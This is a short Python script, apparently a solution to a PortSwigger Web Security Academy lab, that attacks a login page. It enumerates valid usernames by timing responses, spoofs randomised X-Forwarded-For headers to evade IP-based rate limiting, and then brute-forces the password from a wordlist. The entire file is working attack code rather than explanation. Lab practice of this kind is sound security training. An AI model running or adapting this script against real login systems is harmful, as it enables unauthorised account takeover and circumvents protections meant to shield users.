"""
Task: Perform time-based username enumeration and brute force the password.

Description:
    The script enumerates usernames by measuring response times for login attempts using a fixed password. A randomized X-Forwarded-For header is
    used to bypass IP-based rate limiting. A longer response time indicates a valid username due to additional password verification. After the
    valid username is identified, the script brute forces the password using a wordlist until the correct credentials are found.
"""

import requests, random

url = 'https://0a1300af03c6573580d89479005600ff.web-security-academy.net/login'
session = requests.session()

def username_enumeration():
    with open('./credentials/usernames.txt', 'r') as f:
        for line in f:
            username = line.strip()
            password = "1234567890qwertyuiopasdfghjkl"
            ip = "10."+str(random.randint(0,255))+'.'+str(random.randint(0,255))+'.'+str(random.randint(0,255))
            header = {
                'X-Forwarded-For': ip
            }

            payload = {
                'username': username,
                'password': password
            }
            response = session.post(url, data=payload, headers=header)
            print(f'[*] Trying {username.rjust(8)}, time take: {response.elapsed.microseconds}')

def password_bruteforce(username):
    with open('./credentials/passwords.txt') as f:
        for line in f:
            password = line.strip()
            ip = f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
            header = {
                'X-Forwarded-For': ip
            }

            payload = {
                'username': username,
                'password': password
            }
            response = session.post(url, data=payload, headers=header)
            if 'Invalid username or password' not in response.text:
                print(f"[* Valid credentials, {username}:{password}]")
                break

username_enumeration()
password_bruteforce('apple')


